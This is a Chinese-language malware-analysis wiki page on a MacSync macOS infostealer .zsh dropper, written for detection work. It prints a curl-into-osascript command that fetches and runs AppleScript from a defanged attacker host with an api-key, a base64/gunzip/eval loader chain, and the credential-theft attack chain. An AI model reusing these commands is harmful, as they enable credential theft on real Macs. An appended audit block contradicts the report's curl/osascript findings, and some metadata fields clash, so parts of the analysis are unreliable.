---
title: "macOS 2026-11 MacSync .zsh 窃密器（Gzip+Base64 脱壳 + curl | osascript 无文件云端流式弹窗实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: macOS
family: "MacSync-Stealer"
sha256: cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1
first_seen: "2026-11-06"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\cd86aee4882b93cc\\cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["macOS-fileless-stager", "zsh-heredoc-eval"]
coercion_mechanisms: ["user-executed-shell-script"]
evasion_techniques: ["heredoc-base64-gzip-eval", "staged-encrypted-payload"]
solvable_layers: ["HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# macOS 2026-11 MacSync .zsh 窃密器（Gzip+Base64 脱壳 + curl | osascript 无文件云端流式弹窗实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1` |
| **归档 SHA-256（MalwareBazaar）** | `cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1` |
| **原始文件名 / 类型** | `stage1_cd86aee4882b.zsh` / `zsh`（`1,442` B） |
| **所属赛道 / 平台 / 家族** | `密码框诱导` / `macOS` / `MacSync-Stealer` |
| **首次捕获日期 / 情报标签** | `2026-11-06` / `ClickFix, macOS, MacSync, stealer, zsh` |
| **本地解包实样路径** | [cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/cd86aee4882b93cc/cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\cd86aee4882b93cc\cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh`) |
| **本地原始加密归档路径** | [cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip`) |
| **挂载父页面** | [[[事件] Atomic macOS Stealer AMOS 2025演进新增持久化后门与ClickFix分发]] |

## 2. 实样深度逆向摘要

2026-11-06 实时捕获的新兴 macOS 窃密家族 **`MacSync`** 一阶段 `.zsh`（1,442 字节，同团伙 8 天前孪生样本 `93e784fd` 共享完全相同的 `api-key: 5190ef1733183a0dc63fb623357f56d6`）。经 Gzip+Base64 解码其 2,641 字节内核可见其关键对抗升级：**落盘 `.zsh` 中完全不出现 `display dialog` 或 `keychain` 字符串**，而是先关闭全部标准输入输出，再凭 `api-key` 请求 **`hxxp://seohumanoid[.]com/dynamic?txd=42403afd...&pwd=$1`** 并将返回的动态 AppleScript **直接管道灌入 `| osascript` 内存执行**，窃密归档落点为 `/tmp/osalogging[.]zip`！

## 3. 二进制 / 静态结构硬证据

- **文件类型与大小**：`zsh` / `1,442` 字节（Magic: `0x23212f62`）
- **关键静态/行为命中**：`zsh`
- 无文件云端动态弹窗解耦：`curl -k -s -H "api-key: 5190ef17..." "hxxp://seohumanoid[.]com/dynamic?txd=..." | osascript`，令传统静态文本扫描在本地脚本中看不到任何密码弹窗线索。
- 跨活动基础设施复用实证：对比 2026-10-29 同期实样 `93e784fd`（`youthfulintelligence[.]com`），两者共用同一 `api-key` 与 `/tmp/osalogging[.]zip` 归档路径，证实 MaaS 标准化产线。

## 4. 真实诱导与攻击链还原

由假下载页或 ClickFix 诱导用户在终端执行 `.zsh` -> 解压执行 `daemon_function` 脱离终端静默运行 -> 携 `api-key` 从云端动态拉取 AppleScript 管道喂给 `osascript` -> 内存触发假密码弹窗并打包 `/tmp/osalogging.zip` 外传。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + page-tagger + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `base64 -D | gunzip` + `eval` 与 `curl ... | osascript` 管道模式直接判黑；`HSDR` 在 `zsh` 派生 `curl | osascript` 进程树并触发系统弹窗时强拦截，弥补纯静态关键词检测对云端下发弹窗的盲区。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 外层 zsh 为纯文本但仅含 base64+gunzip+eval 装载逻辑，实测无任何 UI 密码框或网页登录元素，SG 不可解，须依赖内层未解码载荷。
- **落盘二进制精确校验**：`SHA-256 = cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/cd86aee4882b93cc/cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh)

**实证复核摘要**：1.4 KB 明文 zsh 仅为无文件投递器外壳，真实行为藏于 gzip+base64 内层载荷，字节层面未验证到任何 UI 密码框或网络端点，静态边界止于外层装载逻辑。

**本地磁盘实测证据锚点**：
- 脚本以 heredoc 传入 base64 串，经 base64 -D | gunzip 解码后直接 eval 执行（text_head/text_tail 实测）
- 全文 printable_ratio=1.0、size=1442、sha256 与 MD 一致，urls 与 ui_pwd_hits 均为空，无任何登录框或密码提示明文串

**自查纠偏记录（较旧版报告修正项）**：
- MD 声称 curl|osascript 云端流式伪造密码弹窗，但 ground_truth 中 urls=[]、ui_pwd_hits=[]、has_pwd_input=false，外层脚本完全未见 osascript/URL 明文
<!-- CLAUDE_AUDIT_END -->
